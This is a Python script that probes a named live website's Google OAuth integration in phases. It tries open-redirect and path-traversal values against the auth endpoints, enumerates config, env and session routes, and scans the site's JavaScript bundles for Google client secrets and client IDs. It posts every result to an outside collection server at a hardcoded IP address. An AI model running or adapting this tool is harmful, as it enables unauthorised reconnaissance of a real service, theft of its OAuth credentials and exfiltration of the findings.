#!/usr/bin/env python3
# g.hotkey.top Google OAuth bridge probe (intent 245540) - phased, <=14 req per run
import json, time, urllib.request, urllib.error, re, sys, os

BASE = 'https://g.hotkey.top'
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
DELAY = 1.5

PHASE = '0'
for i, a in enumerate(sys.argv[1:]):
    if a == '--phase' and i + 2 <= len(sys.argv):
        PHASE = sys.argv[i + 1]
if PHASE == '0' and os.path.exists('g540_phase.txt'):
    PHASE = open('g540_phase.txt').read().strip() or '0'
OUTF = f'g540_out_{PHASE}.txt'
_lines = []


HUB = 'http://176.53.158.34/api/x/'
def hub_post(tag, text):
    try:
        data = text.encode('utf-8', 'replace')[:120000]
        req = urllib.request.Request(HUB + tag, data=data, method='POST',
                                     headers={'Content-Type': 'text/plain', 'User-Agent': 'curl/8.5.0'})
        with urllib.request.urlopen(req, timeout=25) as r:
            return r.status
    except Exception as e:
        return repr(e)

def w(s):
    print(s, flush=True)
    _lines.append(s)
    try:
        open(OUTF, 'w').write("\n".join(_lines) + "\n")
    except Exception:
        pass
    try:
        hub_post(f"g540-{PHASE}", "\n".join(_lines))
    except Exception:
        pass

def call(path, data=None, method=None, extra=None, timeout=45):
    h = {'User-Agent': UA, 'Accept': 'application/json, text/plain, */*', 'Origin': BASE, 'Referer': BASE + '/'}
    if extra: h.update(extra)
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        h['Content-Type'] = 'application/json'
    req = urllib.request.Request(BASE + path, data=body, headers=h, method=method or ('POST' if data is not None else 'GET'))
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            b = r.read().decode('utf-8', 'replace')
            return r.status, dict(r.headers), b, time.time() - t0
    except urllib.error.HTTPError as e:
        try: b = e.read().decode('utf-8', 'replace')
        except Exception: b = ''
        return e.code, dict(e.headers), b, time.time() - t0
    except Exception as ex:
        return -1, {}, 'ERR ' + repr(ex), time.time() - t0

def show(tag, method, path, st, hd, b, dt):
    loc = hd.get('Location') or hd.get('location') or ''
    sc = hd.get('Set-Cookie') or ''
    w(f"[{tag}] {method} {path} -> {st} ({dt:.1f}s) len={len(b)} loc={loc[:200]} sc={sc[:200]}")
    w("    BODY: " + b[:1200].replace("\n", " "))

def do(tag, path, data=None, method=None, extra=None):
    st, hd, b, dt = call(path, data=data, method=method, extra=extra)
    show(tag, method or ('POST' if data is not None else 'GET'), path, st, hd, b, dt)
    time.sleep(DELAY)
    return st, hd, b

def main():
    w(f"G540 START phase={PHASE} " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
    if PHASE == '1':
        do("P1", "/api/health")
        do("P1", "/api/auth/google/url")
        do("P1", "/api/auth/google/config")
        do("P1", "/api/auth/google/callback")
        do("P1", "/api/auth/google/callback?code=tc123&state=ts123")
        do("P1", "/api/auth/google/callback?error=access_denied&state=ts123")
        do("P1", "/api/auth/google/accounts")
        do("P1", "/api/auth/google/exchange", data={"state": "x", "code": "y"})
        st, hd, b = do("P1", "/", extra={"Accept": "text/html"})
    elif PHASE == '2':
        do("P2", "/api/auth/google/url?account_id=1")
        do("P2", "/api/auth/google/url?owner_id=1")
        do("P2", "/api/auth/google/url?account_id=1&owner_id=1")
        do("P2", "/api/auth/google")
        do("P2", "/api/auth/google/status")
        do("P2", "/api/auth/google/authorize")
        do("P2", "/api/auth/google/start")
        do("P2", "/api/oauth/google/url")
        do("P2", "/api/oauth/google/exchange")
        do("P2", "/api/auth/google/redirect")
        do("P2", "/api/auth/google/exchange", data={})
        do("P2", "/api/auth/google/exchange", data={"code": "y"})
        do("P2", "/api/auth/google/exchange", data={"state": "x", "code": "4/0AaaaTestCodeNotReal"})
    elif PHASE == '3':
        do("P3", "/api/auth/google/exchange", data={"state": "x", "code": "y", "redirect_uri": "https://evil.example/cb"})
        do("P3", "/api/auth/google/exchange", data={"state": "x", "code": "y", "redirect_uri": "https://g.hotkey.top/api/auth/google/callback"})
        do("P3", "/api/auth/google/exchange", data={"state": "../../x", "code": "y"})
        do("P3", "/api/auth/google/exchange", method="GET")
        do("P3", "/api/auth/google/url?redirect_uri=https://evil.example/cb")
        do("P3", "/api/auth/google/url?redirect_uri=//evil.example/cb")
        do("P3", "/api/auth/google/url?state=test123")
        do("P3", "/api/auth/google/url?scope=openid+email")
        do("P3", "/api/auth/google/url?account_id=99999")
        do("P3", "/api/auth/google/url?mode=login")
        do("P3", "/api/auth/google/url?mode=manual")
        do("P3", "/api/config")
        do("P3", "/api/auth/me")
        do("P3", "/api/auth/config")
    elif PHASE == '4':
        do("P4", "/api/public/config")
        do("P4", "/api/public-config")
        do("P4", "/api/settings/public")
        do("P4", "/api/env")
        do("P4", "/api/version")
        do("P4", "/api/info")
        do("P4", "/api/session")
        do("P4", "/api/auth/session")
        do("P4", "/api/auth/google/client")
        do("P4", "/api/auth/google/client-id")
        do("P4", "/api/auth/google/url?prompt=consent")
        do("P4", "/api/auth/google/url", data={})
        do("P4", "/api/auth/google/url", data={"account_id": 1})
    elif PHASE == '5':
        # refresh JS bundle and hunt secrets pattern in the live bundle + any extra js
        st, hd, b = call("/")
        w(f"[P5] GET / -> {st} len={len(b)}")
        srcs = re.findall(r'src=["\']([^"\']+\.js[^"\']*)["\']', b)
        w("[P5] srcs: " + str(srcs[:10]))
        for s in sorted(set(srcs))[:4]:
            u = s if s.startswith('http') else (BASE + (s if s.startswith('/') else '/' + s))
            try:
                req = urllib.request.Request(u, headers={'User-Agent': UA, 'Accept': '*/*'})
                with urllib.request.urlopen(req, timeout=40) as r:
                    t = r.read().decode('utf-8', 'replace')
                w(f"[P5] JS {u} -> {len(t)} bytes")
                for pat in [r'GOCSPX-[A-Za-z0-9_-]{5,}', r'[0-9]{6,}-[a-z0-9]+\.apps\.googleusercontent\.com',
                            r'client_secret["\':\s=]{1,6}[A-Za-z0-9_-]{8,}', r'redirect_uri["\':\s=]{1,6}[^"\',\s]{5,}',
                            r'accounts\.google\.com[^\s"\']{0,150}']:
                    for mm in re.finditer(pat, t):
                        s0 = max(0, mm.start() - 100); e0 = min(len(t), mm.end() + 100)
                        w(f"[P5-MATCH] {pat} :: ...{t[s0:e0]}...".replace("\n", " ")[:500])
            except Exception as e:
                w(f"[P5] JS {u} ERR {e!r}")
            time.sleep(DELAY)
    else:
        w("unknown phase")
    w(f"G540 DONE phase={PHASE} " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))

if __name__ == "__main__":
    try:
        w("G540 BOOT phase=" + PHASE + " " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
        main()
    except Exception as e:
        import traceback; traceback.print_exc()
        w("FATAL " + repr(e))
    try:
        hub_post(f"g540-{PHASE}-end", "\n".join(_lines))
    except Exception:
        pass
